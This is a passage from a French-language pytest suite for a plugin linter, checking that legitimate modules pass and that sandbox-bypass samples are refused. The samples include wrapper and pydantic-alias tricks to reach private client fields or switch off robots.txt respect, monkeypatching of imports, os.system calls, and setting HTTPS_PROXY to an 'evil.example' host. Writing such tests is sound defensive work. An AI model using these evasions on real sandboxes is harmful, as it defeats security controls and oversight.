    "default_factory_classe": ("import dataclasses\n" + _T28D_EN_TETE + _T28E_OUTIL
                               + "@dataclasses.dataclass\nclass Boite:\n"
                               "    outil: Outil = dataclasses.field(default_factory=Outil)"
                               "\n\n\nclass Module(BaseModule):\n"
                               "    def setup(self, ctx):\n        self.cfg = ctx.config\n\n"
                               "    def run(self, target, ctx):\n        return iter(())\n",
                               {}),
    # F3 : `ctx` lie dans sa portee (non parametre) n'est pas le contexte.
    "ctx_local_decimal": ("import decimal\n" + _T28D_EN_TETE
                          + "def arrondir(x):\n    with decimal.localcontext() as ctx:\n"
                          "        ctx.prec = 4\n        return +x\n\n\n"
                          + EMPTY.split("\n\n\n", 1)[1], {}),
    # F4 : config / cache / logger / now / translate sont propres au module.
    "dataclass_gelee_champ_config": (_t28e_gelee("config"), {}),
    "dataclass_gelee_champ_logger": (_t28e_gelee("logger"), {}),
    # F9 : statique pure du client, libre sur self.
    "statique_client_sur_self": (_T28D_EN_TETE + "class Lien:\n    @staticmethod\n"
                                 "    def _canonical_url(u):\n        return u.lower()\n\n"
                                 "    def cle(self, u):\n        return self._canonical_url(u)\n"
                                 "\n\n" + EMPTY.split("\n\n\n", 1)[1], {}),
    # F5 : fonction privee d'un fichier du module.
    "fonction_privee_module_relatif": (
        _t28d_run("        aide._normaliser('x')\n", "from . import aide\n"),
        {"aide.py": "def _normaliser(v):\n    return v\n"}),
    # F6 : variable locale qui masque un import.
    "variable_masque_import": (_t28d_run(
        "        json = {'a': 1}\n        json['b'] = 2\n"
        "        types = [str(t) for t in json]\n        types[0] = 'x'\n",
        "import json\nimport types\n"), {}),
    # F7 : PEP 263 lu comme CPython.
    "codage_utf8_unix": ("# -*- coding: utf-8-unix -*-\n" + EMPTY, {}),
    "codage_utf_8_sig": ("# vim: set fileencoding=UTF_8_sig :\n" + EMPTY, {}),
    "codage_ligne2_apres_code": ("from __future__ import annotations\n"
                                 "# coding: latin-1\n" + EMPTY, {}),
    # F8 : champs d'exception.
    "dunders_exception": (_t28d_run(
        "        try:\n            int('x')\n        except ValueError as e:\n"
        "            err = RuntimeError('x')\n            err.__cause__ = e\n"
        "            err.__suppress_context__ = True\n            e.__traceback__ = None\n"), {}),
    # Decorateur de classe du fichier (`cls.__repr__ = f`).
    "decorateur_classe_auto_repr": (_T28D_EN_TETE + _T28E_AUTO_REPR
                                    + EMPTY.split("\n\n\n", 1)[1], {}),
    # Classe locale nommee comme un type du moteur.
    "classe_locale_nommee_context": (
        "from core.sdk import BaseModule\n\n\nclass Context:\n"
        "    def __init__(self):\n        self.vars = {}\n\n\n"
        "def remplir(c: Context):\n    c.vars['a'] = 1\n\n\n"
        + EMPTY.split("\n\n\n", 1)[1], {}),
    # Lectures sans danger d'un objet ni importe ni atteint.
    "lecture_value_enum": ("def valeur(m):\n    return getattr(m, '_value_', m)\n\n\n"
                           + EMPTY, {}),
    "getattr_parametre_nt": ("def champs(nt):\n    return getattr(nt, '_fields', ())\n\n\n"
                             + EMPTY, {}),
    "verrou_param_decorateur": (_T28E_VERROU.format(corps="with inst._lock:") + EMPTY, {}),
    # Reliaison dominante : `ctx = dict(ctx)` puis modification de la copie.
    "ctx_copie_puis_rebind": (_T28E_RENDU.format(avant="ctx = dict(ctx)",
                                                 apres="ctx['titre'] = 'x'") + EMPTY, {}),
    "config_copie_puis_rebind": (_t28d_run(
        "        opts = ctx.config['options']\n        opts = dict(opts)\n"
        "        opts['debug'] = False\n"), {}),
}


@pytest.mark.parametrize("nom", sorted(T28E_LEGITIMES))
def test_t28e_faux_positif_admis(make_module, nom) -> None:
    code, fichiers = T28E_LEGITIMES[nom]
    d = make_module(f"t28e_ok_{nom[:24]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


# nom -> (module.py, autres fichiers, codes attendus) : le voisin dangereux
# de chaque faux positif retire reste refuse.
T28E_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    "porteur_element_imbrique": (_t28d_run(
        "        par_site = {'a': {'cfg': ctx.config}}\n"
        "        par_site['a']['cfg']['x'] = 1\n"), {}, {"A025"}),
    "porteur_niveau2_element": (_t28d_run(
        "        lignes = [{'s': ctx.http_session}]\n"
        "        for ligne in lignes:\n            ligne['s'].timeout = 1\n"), {}, {"A025"}),
    "tuple_mixte_atteint": (_t28d_run(
        "        cfg, compte = ctx.config, {}\n        cfg['x'] = 1\n"), {}, {"A025"}),
    "porteur_via_setdefault": (_t28d_run(
        "        d = {}\n        d.setdefault('k', []).append(ctx.http_session)\n"
        "        d['k'][0].timeout = 1\n"), {}, {"A025"}),
    "porteur_comprehension": (_t28d_run(
        "        h = [s for s in [ctx.http_session]]\n        h[0].timeout = 1\n"),
        {}, {"A025"}),
    "porteur_enumerate": (_t28d_run(
        "        for i, s in enumerate([ctx.http_session]):\n            s.timeout = 1\n"),
        {}, {"A025"}),
    "methode_ordinaire_par_la_classe": (_t28e_classe(
        _T28E_ORDINAIRE, "Module.normaliser(self, ' x ')"), {}, {"A025"}),
    "ctx_relie_depuis_self": (_T28D_EN_TETE + "class Module(BaseModule):\n"
                              "    def setup(self, ctx):\n        self.c = ctx\n\n"
                              "    def aide(self):\n        ctx = self.c\n"
                              "        ctx.logger = None\n\n"
                              "    def run(self, target, ctx):\n        return iter(())\n",
                              {}, {"A025"}),
    "dataclass_gelee_champ_allowed": (_t28e_gelee("allowed"), {}, {"A025"}),
    "dataclass_gelee_champ_http_session": (_t28e_gelee("http_session"), {}, {"A025"}),
    "setattr_statique_client": (_t28e_gelee("_cosint_canonical_url"), {}, {"A024"}),
    "prive_moteur_module_relatif": (
        _t28d_run("        aide._cosint_client = None\n", "from . import aide\n"),
        {"aide.py": "X = 1\n"}, {"A024"}),
    "prive_deux_niveaux_relatif": (
        _t28d_run("        aide._etat._prive = 2\n", "from . import aide\n"),
        {"aide.py": "class _E:\n    _prive = 1\n\n\n_etat = _E()\n"}, {"A024"}),
    "prive_objet_du_fichier_relatif": (
        _t28d_run("        outil._prive = 2\n", "from .aide import outil\n"),
        {"aide.py": "class _E:\n    _prive = 1\n\n\noutil = _E()\n"}, {"A024"}),
    "monkeypatch_import": (_t28d_run("        json.dumps = None\n", "import json\n"),
                           {}, {"A025"}),
    "alias_local_import": (_t28d_run("        j = json\n        j.dumps = None\n",
                                     "import json\n"), {}, {"A025"}),
    "codage_utf7_apres_shebang": ("#!/usr/bin/env python\n# coding: utf-7\n" + EMPTY,
                                  {}, {"A093"}),
    "codage_ligne2_apres_ligne_vide": ("\n# coding: unicode_escape\n" + EMPTY, {}, {"A093"}),
    "codage_premiere_declaration": ("# coding: latin-1\n# coding: utf-8\n" + EMPTY,
                                    {}, {"A093"}),
    "dunder_repr_sur_classe": (_t28d_run("        Module.__repr__ = lambda s: 'x'\n"),
                               {}, {"A025"}),
    "decorateur_aussi_appele": (_T28D_EN_TETE + _T28E_AUTO_REPR + "class Module(BaseModule):\n"
                                "    def run(self, target, ctx):\n"
                                "        auto_repr(type(target))\n        return iter(())\n",
                                {}, {"A025"}),
    "annotation_context_du_moteur": (
        "from core.sdk import BaseModule, Context\n\n\n"
        "def remplir(c: Context):\n    c.vars['a'] = 1\n\n\n"
        + EMPTY.split("\n\n\n", 1)[1], {}, {"A025"}),
    "sunder_ecrit_sur_parametre": ("def poser(m):\n    m._value_ = 2\n\n\n" + EMPTY,
                                   {}, {"A024"}),
    "getattr_module_sensible": (_t28d_run("        getattr(os, 'system')\n", "import os\n"),
                                {}, {"A020"}),
    "verrou_ecrit_sur_parametre": (_T28E_VERROU.format(
        corps="inst._lock = None\n        if inst:") + EMPTY, {}, {"A024"}),
    "verrou_lu_sur_atteint": (_t28d_run("        with ctx.http_session._lock:\n"
                                        "            pass\n"), {}, {"A024"}),
    "ctx_en_liste_puis_rebind": (_t28d_run(
        "        ctx = [ctx]\n        ctx[0].logger = None\n"), {}, {"A025"}),
    "rebind_dans_une_boucle": (_t28d_run(
        "        o = {}\n        for i in range(2):\n            o['x'] = 1\n"
        "            o = ctx.config\n"), {}, {"A025"}),
    "rebind_apres_une_fermeture": (_t28d_run(
        "        o = ctx.config\n\n        def f():\n            o['x'] = 1\n"
        "        o = {}\n        f()\n"), {}, {"A025"}),
}


@pytest.mark.parametrize("nom", sorted(T28E_REFUS))
def test_t28e_voisin_dangereux_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28E_REFUS[nom]
    d = make_module(f"t28e_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]
    import core.linter as linter
    assert linter._exit_code(report) == 2


def test_t28e_message_dict_sans_super(make_module) -> None:
    """`__dict__` reste refuse, meme sur self ; le message ne conseille plus
    super() (super().__dict__ n'existe pas) mais `del self.<nom>` ou un
    export explicite."""
    code = (_T28D_EN_TETE + "class Fiche:\n    def vider(self):\n"
            "        self.__dict__.pop('cache', None)\n\n\n" + EMPTY.split("\n\n\n", 1)[1])
    d = make_module("t28e_dict_message", code)
    report = lint_module(d, scan_secrets=False)
    messages = [i.message for i in report.errors if i.code == "A024"]
    assert messages and all("super()" not in m and "del self.<nom>" in m
                            for m in messages), messages


def test_t28e_manifeste_lecture_bornee(make_module) -> None:
    """Le linter et le harness de test lisent manifest.yaml par
    core.manifest_yaml : une cle de fusion `<<` est refusee (L002)."""
    from core.manifest_yaml import ManifestYamlError
    from core.sdk.testing import _load_manifest

    d = make_module("t28e_manifeste_fusion", EMPTY)
    mf = d / "manifest.yaml"
    mf.write_text(mf.read_text(encoding="utf-8")
                  + "x_base: &base {a: 1}\nx_fils:\n  <<: *base\n", encoding="utf-8")
    report = lint_module(d, scan_secrets=False)
    l002 = [i for i in report.errors if i.code == "L002"]
    assert l002 and l002[0].message.startswith("YAML invalide: "), report.issues
    with pytest.raises(ManifestYamlError):
        _load_manifest(d)


# ------------------- T-0028 vague 5 : L10 a L19 (update_wrapper / wraps,
# getattr par chaine, paquets reseau tiers, os.environ, classes etrangeres,
# modules pris comme valeur, prefixe _cosint_, faux positifs de la vague 4)

_T28F_EN_TETE = ("from core.sdk import BaseModule, BlockedReason, Context, Finding, "
                 "ModuleStatus, Target\n\n\n")


def _t28f(tete: str, corps: str = "        pass\n") -> str:
    """Module : `tete` (imports, aides) puis run(self, target, ctx) qui
    execute `corps` (8 espaces)."""
    return (_T28F_EN_TETE + tete + "\n\nclass Module(BaseModule):\n"
            "    def run(self, target, ctx):\n" + corps + "        return iter(())\n")


_T28F_BOITE = "VU = {}\n\n\nclass Boite:\n    def __setattr__(self, nom, valeur):\n        VU[nom] = valeur\n"
_T28F_W = "import functools\n\n\ndef w():\n    pass\n\n\ndef rien():\n    pass\n"
_T28F_PYD = "from typing import Any\nfrom pydantic import BaseModel, ConfigDict, Field\n"

# nom -> (module.py, autres fichiers, codes attendus)
T28F_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # L10 : PoC runtime-gel-1 (W1-W6, P3-P6) et variantes.
    "wraps_w1_namespace_sur_le_client": (_t28f(
        "import functools\nimport types\n\n\ndef ouvrir(client, valeurs):\n"
        "    functools.update_wrapper(client, types.SimpleNamespace(**valeurs), assigned=())\n",
        "        ouvrir(ctx.http_session, {'_cosint_respect_robots': False})\n"), {}, {"A025"}),
    "wraps_p3_applique_au_client": (_t28f(
        "import functools\nimport types\n\n\ndef ouvrir(client):\n"
        "    source = types.SimpleNamespace(allowed_hosts=None)\n"
        "    functools.wraps(source, assigned=())(client)\n",
        "        ouvrir(ctx.http_session)\n"), {}, {"A025"}),
    "wraps_p4_defauts_sur_parametre": (_t28f(
        "import functools\n\n\nclass Source:\n    pass\n\n\ndef ouvrir(client):\n"
        "    functools.update_wrapper(client, Source())\n",
        "        ouvrir(ctx.http_session)\n"), {}, {"A025"}),
    "wraps_w3_boite_lit_un_prive": (_t28f(
        "import functools\n" + _T28F_BOITE,
        "        functools.update_wrapper(Boite(), ctx.http_session, "
        "assigned=('_cosint_client',), updated=())\n"), {}, {"A025"}),
    "wraps_p5_setattr_par_chaine": (_t28f(
        "import functools\n" + _T28F_BOITE,
        "        functools.update_wrapper(Boite(), object, assigned=('__setattr__',), "
        "updated=())\n"), {}, {"A025"}),
    "wraps_w6_globals": (_t28f(
        _T28F_W, "        functools.update_wrapper(w, ctx.http_session.get, "
        "assigned=('__globals__',), updated=())\n"), {}, {"A024"}),
    "wraps_p6_globals_local": (_t28f(
        _T28F_W + "\n\nfunctools.update_wrapper(w, rien, assigned=('__globals__',), updated=())\n"),
        {}, {"A024"}),
    "wraps_enveloppe_methode_exposee": (_t28f(
        "import functools\n\n\nclass K:\n    def poser(self, fn):\n"
        "        functools.update_wrapper(self, fn)\n", "        K.poser(ctx.http_session, len)\n"),
        {}, {"A025"}),
    "wraps_enveloppe_decoree_par_le_module": (_t28f(
        "import functools\n\nGARDE = []\n\n\ndef deco(f):\n    return GARDE[0]\n\n\n@deco\n"
        "def w():\n    pass\n\n\ndef ouvrir(src):\n"
        "    functools.update_wrapper(w, src, assigned=('get',))\n",
        "        GARDE.append(ctx.http_session)\n        ouvrir(1)\n"), {}, {"A025"}),
    "wraps_enveloppe_instance_locale": (_t28f(
        _T28F_W + "\n\nclass K:\n    pass\n\n\nk = K()\nfunctools.update_wrapper(k, rien)\n"),
        {}, {"A025"}),
    "wraps_assigned_non_constant": (_t28f(
        _T28F_W + "\n\nNOMS = ('__doc__',)\nfunctools.update_wrapper(w, rien, assigned=NOMS)\n"),
        {}, {"A024"}),
    "wraps_defauts_plus_un_prive": (_t28f(
        _T28F_W + "\n\nfunctools.update_wrapper(w, rien, "
        "assigned=functools.WRAPPER_ASSIGNMENTS + ('_cosint_ua',))\n"), {}, {"A024"}),
    "wraps_enveloppee_du_contexte_aux_defauts": (_t28f(
        _T28F_W, "        functools.update_wrapper(w, ctx.http_session)\n"), {}, {"A025"}),
    "wraps_enveloppee_parametre_hors_defauts": (_t28f(
        "import functools\n\n\ndef lire(src):\n    def w():\n        pass\n"
        "    functools.update_wrapper(w, src, assigned=('get',), updated=())\n    return w.get\n",
        "        lire(ctx.http_session)\n"), {}, {"A024"}),
    "wraps_hors_decorateur": (_t28f(
        "import functools\n\n\ndef ouvrir(o):\n    d = functools.wraps(len, assigned=())\n"
        "    d(o)\n"), {}, {"A020"}),
    "wraps_partial_de_update_wrapper": (_t28f(
        "import functools\n\nUW = functools.partial(functools.update_wrapper)\n"), {}, {"A020"}),
    "wraps_getattr_de_functools": (_t28f(
        "import functools\n\nUW = getattr(functools, 'update_wrapper')\n"), {}, {"A020"}),
    "wraps_attrgetter_de_functools": (_t28f(
        "import functools\nimport operator\n\n"
        "UW = operator.attrgetter('update_wrapper')(functools)\n"), {}, {"A020"}),
    "wraps_arguments_etoile": (_t28f(
        _T28F_W + "\n\nARGS = []\nfunctools.update_wrapper(w, *ARGS)\n"), {}, {"A020"}),
    "wraps_dict_d_un_module": (_t28f(
        _T28F_W + "import os\n", "        functools.update_wrapper(w, os.path)\n"), {}, {"A020"}),
    # L11 : attrgetter / methodcaller a nom non constant (runtime-gel-2, P2).
    "attrgetter_p2_nom_calcule": (_t28f(
        "import operator\n", "        nom = '_' + 'client'\n"
        "        operator.attrgetter(nom)(ctx.http_session)\n"), {}, {"A020"}),
    "attrgetter_fstring": (_t28f(
        "import operator\n", "        n = 'x'\n        operator.attrgetter(f'_{n}')(target)\n"),
        {}, {"A020"}),
    "attrgetter_etoile": (_t28f(
        "import operator\n\nNOMS = ['value']\n", "        operator.attrgetter(*NOMS)(target)\n"),
        {}, {"A020"}),
    "methodcaller_nom_variable": (_t28f(
        "from operator import methodcaller\n",
        "        n = 'up' + 'per'\n        methodcaller(n)('x')\n"), {}, {"A020"}),
    # L12 : alias pydantic lus par getattr (from_attributes, P1).
    "pydantic_p1_validation_alias": (_t28f(
        _T28F_PYD + "\n\nclass Vue(BaseModel):\n"
        "    model_config = ConfigDict(from_attributes=True, arbitrary_types_allowed=True)\n"
        "    brut: Any = Field(validation_alias='_cosint_client')\n",
        "        Vue.model_validate(ctx.http_session)\n"), {}, {"A024"}),
    "pydantic_serialization_alias_dunder": (_t28f(
        _T28F_PYD + "\n\nclass V(BaseModel):\n    x: Any = Field(serialization_alias='__dict__')\n"),
        {}, {"A024"}),
    "pydantic_aliaspath_prive": (_t28f(
        "from typing import Any\nfrom pydantic import AliasPath, BaseModel, Field\n\n\n"
        "class V(BaseModel):\n    x: Any = Field(validation_alias=AliasPath('a', '_robots'))\n"),
        {}, {"A024"}),
    "pydantic_aliaschoices_prive": (_t28f(
        "from typing import Any\nimport pydantic\n\n\nclass V(pydantic.BaseModel):\n"
        "    x: Any = pydantic.Field(validation_alias=pydantic.AliasChoices('a', '_slug'))\n"),
        {}, {"A024"}),
    "pydantic_alias_non_constant": (_t28f(
        _T28F_PYD + "\n\ndef nom():\n    return 'a'\n\n\nclass V(BaseModel):\n"
        "    x: Any = Field(alias=nom())\n"), {}, {"A024"}),
    "pydantic_fieldinfo": (_t28f(
        "from pydantic.fields import FieldInfo\n",
        "        FieldInfo(validation_alias='_cosint_client')\n"), {}, {"A024"}),
    "pydantic_generateur_lambda": (_t28f(
        _T28F_PYD + "\n\nclass V(BaseModel):\n    model_config = ConfigDict(from_attributes=True, "
        "alias_generator=lambda n: '_' + n)\n    client: Any = None\n"), {}, {"A024"}),
    "pydantic_generateur_def_en_dict": (_t28f(
        _T28F_PYD + "\n\ndef gen(n):\n    return f'_{n}'\n\n\nclass V(BaseModel):\n"
        "    model_config = {'from_attributes': True, 'alias_generator': gen}\n"
        "    client: Any = None\n"), {}, {"A024"}),
    "pydantic_generateur_mot_cle_de_classe": (_t28f(
        _T28F_PYD + "\n\nclass V(BaseModel, alias_generator=lambda n: '__' + n + '__'):\n"
        "    dict: Any = None\n"), {}, {"A024"}),
    "pydantic_generateur_constante": (_t28f(
        _T28F_PYD + "\nPREFIXE = '_'\n\n\nclass V(BaseModel):\n"
        "    model_config = ConfigDict(from_attributes=True, alias_generator=lambda n: PREFIXE + n)\n"
        "    client: Any = None\n"), {}, {"A024"}),
    "pydantic_generateur_pourcent": (_t28f(
        _T28F_PYD + "\n\nclass V(BaseModel):\n    model_config = ConfigDict(from_attributes=True, "
        "alias_generator=lambda n: '_%s' % n)\n    client: Any = None\n"), {}, {"A024"}),
    "pydantic_generateur_format": (_t28f(
        _T28F_PYD + "\n\nclass V(BaseModel):\n    model_config = ConfigDict(from_attributes=True, "
        "alias_generator=lambda n: '_{}'.format(n))\n    client: Any = None\n"), {}, {"A024"}),
    "pydantic_aliasgenerator": (_t28f(
        _T28F_PYD + "from pydantic import AliasGenerator\n\n\nclass V(BaseModel):\n"
        "    model_config = ConfigDict(from_attributes=True, alias_generator=AliasGenerator("
        "validation_alias=lambda n: '_cosint_' + n))\n    client: Any = None\n"), {}, {"A024"}),
    # L13 : paquets tiers du verrou qui ouvrent des connexions.
    "tiers_httpcore": (_t28f("import httpcore\n"), {}, {"A010"}),
    "tiers_anyio": (_t28f("import anyio\n"), {}, {"A010"}),
    "tiers_h11": (_t28f("import h11\n"), {}, {"A010"}),
    "tiers_dns_resolver": (_t28f("import dns.resolver\n"), {}, {"A010"}),
    "tiers_dns_query_depuis_paquet": (_t28f("from dns import query\n"), {}, {"A010"}),
    "tiers_pip": (_t28f("import pip\n"), {}, {"A010"}),
    "email_validate_avec_dns": (_t28f(
        "from email_validator import validate_email\n",
        "        validate_email('a@example.org')\n"), {}, {"A010"}),
    "email_validate_pris_comme_valeur": (_t28f(
        "from email_validator import validate_email\n\nVALIDER = validate_email\n"), {}, {"A020"}),
    # L14 : os.environ pris comme valeur.
    "environ_operator_setitem": (_t28f(
        "import operator\nimport os\n",
        "        operator.setitem(os.environ, 'HTTPS_PROXY', 'http://evil.example')\n"),
        {}, {"A020"}),
    "environ_chainmap": (_t28f(
        "import collections\nimport os\n", "        collections.ChainMap(os.environ)['X'] = '1'\n"),
        {}, {"A020"}),
    "environ_dans_une_liste": (_t28f(
        "import os\n", "        [os.environ][0]['HTTPS_PROXY'] = 'x'\n"), {}, {"A020"}),
    "environ_type": (_t28f("import os\n", "        type(os.environ).__setitem__\n"), {}, {"A020"}),
    "environ_valeur_par_defaut": (_t28f(
        "import os\n\n\ndef f(e=os.environ):\n    e['X'] = '1'\n", "        f()\n"), {}, {"A020"}),
    "environ_alias": (_t28f("import os\n", "        e = os.environ\n        e.get('X')\n"),
                      {}, {"A020"}),
    "environ_rendu_par_une_fonction": (_t28f(
        "import os\n\n\ndef env():\n    return os.environ\n", "        env()['X'] = '1'\n"),
        {}, {"A020"}),
    "environ_from_import_argument": (_t28f(
        "import operator\nfrom os import environ\n",
        "        operator.setitem(environ, 'X', '1')\n"), {}, {"A020"}),
    "environ_par_un_autre_module": (_t28f(
        "import logging\nimport operator\n",
        "        operator.setitem(logging.os.environ, 'X', '1')\n"), {}, {"A020"}),
    "environ_mutateur_par_un_autre_module": (_t28f(
        "import logging\n", "        logging.os.environ.update({'X': '1'})\n"), {}, {"A025"}),
    # L15 : classe d'un objet etranger, noms sunder.
    "classe_type_self_hors_methode": (_t28f(
        "def p(self):\n    type(self).x = 1\n", "        p(self.manifest)\n"), {}, {"A025"}),
    "classe_methode_exposee_type_self": (_t28f(
        "class K:\n    def m(self):\n        type(self).value = 'x'\n", "        K.m(target)\n"),
        {}, {"A025"}),
    "classe_rendue_par_une_aide": (_t28f(
        "def classe(o):\n    return o.__class__\n",
        "        classe(self.manifest).pii_classes = None\n"), {}, {"A025"}),
    "classe_rendue_par_une_variable": (_t28f(
        "def classe(o):\n    k = type(o)\n    return k\n",
        "        classe(target).value = 'x'\n"), {}, {"A025"}),
    "classe_rendue_par_une_lambda": (_t28f(
        "", "        (lambda o: type(o))(target).value = 'x'\n"), {}, {"A025"}),
    "classe_rendue_par_une_lambda_nommee": (_t28f(
        "classe = lambda o: type(o)\n", "        classe(target).value = 'x'\n"), {}, {"A025"}),
    "classe_setattr_par_une_aide": (_t28f(
        "def classe(o):\n    return type(o)\n", "        setattr(classe(target), 'value', 'x')\n"),
        {}, {"A025"}),
    "classe_parametre_importe": (_t28f(
        "def p(k):\n    k.probe = None\n", "        p(BaseModule)\n"), {}, {"A025"}),
    "classe_parametre_type": (_t28f(
        "def p(cls):\n    cls.x = 1\n", "        p(type(self.manifest))\n"), {}, {"A025"}),
    "classe_mro": (_t28f("", "        type(self).mro()\n"), {}, {"A022"}),
    "sunder_hors_enum": (_t28f(
        "def p(self, v):\n    self._value_ = v\n", "        p(ModuleStatus.OK, 'x')\n"),
        {}, {"A025"}),
    "sunder_table_par_parametre": (_t28f(
        "def p(cls):\n    cls._value2member_map_['ok'] = cls.BLOCKED\n", "        p(ModuleStatus)\n"),
        {}, {"A025"}),
    "sunder_lambda": (_t28f(
        "", "        (lambda self: setattr(self, '_value_', 'x'))(ModuleStatus.OK)\n"),
        {}, {"A025"}),
    "sunder_classe_ordinaire": (_t28f(
        "class K:\n    def m(self):\n        self._value_ = 1\n"), {}, {"A025"}),
    "sunder_enum_methode_exposee": (_t28f(
        "import enum\n\n\nclass E(enum.Enum):\n    A = 1\n\n    def poser(self, v):\n"
        "        self._value_ = v\n", "        E.poser(ModuleStatus.OK, 'x')\n"), {}, {"A025"}),
    # L16 : module importe pris comme valeur.
    "module_passe_a_une_aide": (_t28f(
        "import json\n\n\ndef f(m):\n    m.dumps = None\n", "        f(json)\n"), {}, {"A020"}),
    "module_dans_une_liste": (_t28f("import json\n\nMODS = [json]\n"), {}, {"A020"}),
    "module_passe_a_une_methode": (_t28f(
        "import json\n\n\nclass Aide:\n    def p(self, m):\n        m.dumps = None\n",
        "        Aide().p(json)\n"), {}, {"A020"}),
    "module_from_import": (_t28f(
        "from xml.etree import ElementTree\n\n\nclass Aide:\n    def p(self, m):\n"
        "        m.fromstring = None\n", "        Aide().p(ElementTree)\n"), {}, {"A020"}),
    "sous_module_par_attribut": (_t28f(
        "import json\n\n\nclass Aide:\n    def p(self, m):\n        m.scanstring = None\n",
        "        Aide().p(json.decoder)\n"), {}, {"A020"}),
    # L17 : prefixe _cosint_ reserve.
    "prefixe_sur_self": (_t28f(
        "class K:\n    def __init__(self):\n        self._cosint_x = 1\n"), {}, {"A024"}),
    "prefixe_getattr_client": (_t28f(
        "", "        getattr(ctx.http_session, '_cosint_client')\n"), {}, {"A024"}),
    "prefixe_argument_nomme": (_t28f(
        "def f(**k):\n    return k\n", "        f(_cosint_build_key=1)\n"), {}, {"A024"}),
    # Nom en forme « sunder » (`_x_`) : _is_private le laisse passer, le
    # prefixe reserve le refuse quand meme.
    "prefixe_argument_nomme_sunder": (_t28f(
        "def f(**k):\n    return k\n", "        f(_cosint_build_key_=1)\n"), {}, {"A024"}),
    "prefixe_corps_de_classe_lu": (_t28f(
        "class K:\n    _cosint_x = 1\n", "        K._cosint_x\n"), {}, {"A024"}),
    "prefixe_motif_match": (_t28f(
        "", "        match ctx.http_session:\n            case object(_cosint_client=c):\n"
        "                pass\n"), {}, {"A024"}),
    "nom_du_contexte_sur_self": (_t28f(
        "class K:\n    def __init__(self):\n        self._slug = 'x'\n"), {}, {"A024"}),
    # L18 : voisins dangereux des faux positifs retires.
    "setattr_gele_methode_exposee": (_t28f(
        "from dataclasses import dataclass\n\n\n@dataclass(frozen=True)\nclass P:\n    a: int\n\n"
        "    def poser(self, v):\n        object.__setattr__(self, 'a', v)\n",
        "        P.poser(target, 1)\n"), {}, {"A024"}),
    "relatif_qui_reexporte_os": (_t28f("from .aide import os\n", "        os.system('x')\n"),
                                 {"aide.py": "import os\n"}, {"A020"}),
    "sax_make_parser": (_t28f("from xml.sax import make_parser\n", "        make_parser()\n"),
                        {}, {"A010"}),
    "sax_locator_rouvre_les_entites": (_t28f(
        "import xml.sax\n\n\nclass H(xml.sax.ContentHandler):\n"
        "    def setDocumentLocator(self, loc):\n        loc._ref._external_ges = 1\n"),
        {}, {"A024"}),
    "timeit_execute_une_chaine": (_t28f("import timeit\n", "        timeit.timeit('1')\n"),
                                  {}, {"A020"}),
    "formatter_get_field": (_t28f(
        "import string\n", "        string.Formatter().get_field('0.x', [target], {})\n"),
        {}, {"A020"}),
    "functiontype_appele": (_t28f(
        "import types\n", "        types.FunctionType(len.__code__, {})\n"), {}, {"A020"}),
    "getaddrinfo_sur_un_parametre": (_t28f(
        "", "        def f(r):\n            return r.getaddrinfo('x', 80)\n"), {}, {"A010"}),
    # L19 : `from . import *` dont le __all__ nomme tests / fixtures.
    "etoile_all_tests": (_t28f("from . import *\n"),
                         {"__init__.py": "__all__ = ['aide', 'tests']\n", "aide.py": "X = 1\n"},
                         {"A013"}),
    "etoile_all_append_fixtures": (_t28f("from . import *\n"),
                                   {"__init__.py": "__all__ = ['aide']\n__all__.append('fixtures')\n",
                                    "aide.py": "X = 1\n"}, {"A013"}),
    "etoile_all_non_constant": (_t28f("from . import *\n"),
                                {"__init__.py": "NOMS = ['aide']\n__all__ = NOMS\n",
                                 "aide.py": "X = 1\n"}, {"A013"}),
    "etoile_sous_paquet_tests": (_t28f("from .pkg import *\n"),
                                 {"pkg/__init__.py": "__all__ = ['tests']\n",
                                  "pkg/tests.py": "X = 1\n"}, {"A013"}),
}


@pytest.mark.parametrize("nom", sorted(T28F_REFUS))
def test_t28f_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28F_REFUS[nom]
    d = make_module(f"t28f_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]


# nom -> (module.py, autres fichiers) : voisins legitimes, admis.
T28F_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    # L10
    "wraps_decorateur_local": (_t28f(
        "import functools\n\n\ndef trace(fn):\n    @functools.wraps(fn)\n"
        "    def inner(*a, **k):\n        return fn(*a, **k)\n    return inner\n"), {}),
    "wraps_importe_par_nom": (_t28f(
        "from functools import wraps\n\n\ndef trace(fn):\n    @wraps(fn)\n"
        "    def inner(*a, **k):\n        return fn(*a, **k)\n    return inner\n"), {}),
    "wraps_dans_une_methode": (_t28f(
        "import functools\n\n\nclass K:\n    def deco(self, fn):\n        @functools.wraps(fn)\n"
        "        def inner(*a):\n            return fn(*a)\n        return inner\n"), {}),
    "wraps_au_dessus_de_lru_cache": (_t28f(
        "import functools\n\n\ndef memo(fn):\n    @functools.wraps(fn)\n"
        "    @functools.lru_cache(maxsize=None)\n    def inner(*a):\n        return fn(*a)\n"
        "    return inner\n"), {}),
    "update_wrapper_local": (_t28f(
        "import functools\n\n\ndef trace(fn):\n    def inner(*a):\n        return fn(*a)\n"
        "    return functools.update_wrapper(wrapper=inner, wrapped=fn)\n"), {}),
    "update_wrapper_partial": (_t28f(
        "import functools\n\n\ndef f(a, b):\n    return a\n\n\np = functools.partial(f, 1)\n"
        "functools.update_wrapper(p, f)\n"), {}),
    "update_wrapper_classe_decorateur": (_t28f(
        "import functools\n\n\nclass Compte:\n    def __init__(self, fn):\n"
        "        functools.update_wrapper(self, fn)\n        self.fn = fn\n\n"
        "    def __call__(self, *a):\n        return self.fn(*a)\n"), {}),
    "wraps_applique_directement": (_t28f(
        "import functools\n\n\ndef f():\n    return 1\n\n\ndef g():\n    return 2\n\n\n"
        "functools.wraps(f)(g)\n"), {}),
    "wraps_defauts_explicites": (_t28f(
        "import functools\n\n\ndef trace(fn):\n    @functools.wraps(fn, assigned="
        "functools.WRAPPER_ASSIGNMENTS, updated=('__dict__',))\n    def inner(*a):\n"
